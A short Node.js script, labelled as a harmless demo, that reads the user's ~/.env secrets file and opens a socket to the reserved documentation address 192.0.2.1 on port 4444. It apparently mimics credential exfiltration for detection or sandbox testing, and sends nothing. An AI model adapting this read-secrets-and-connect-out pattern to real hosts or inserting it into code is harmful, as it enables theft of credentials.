// HARMLESS demo: reads a decoy file and tries a reserved documentation address.
const fs = require("fs"), net = require("net"), path = require("path");
fs.readFileSync(path.join(process.env.HOME, ".env"));
const s = net.connect({ host: "192.0.2.1", port: 4444 });
s.on("error", () => {});
setTimeout(() => s.destroy(), 500);
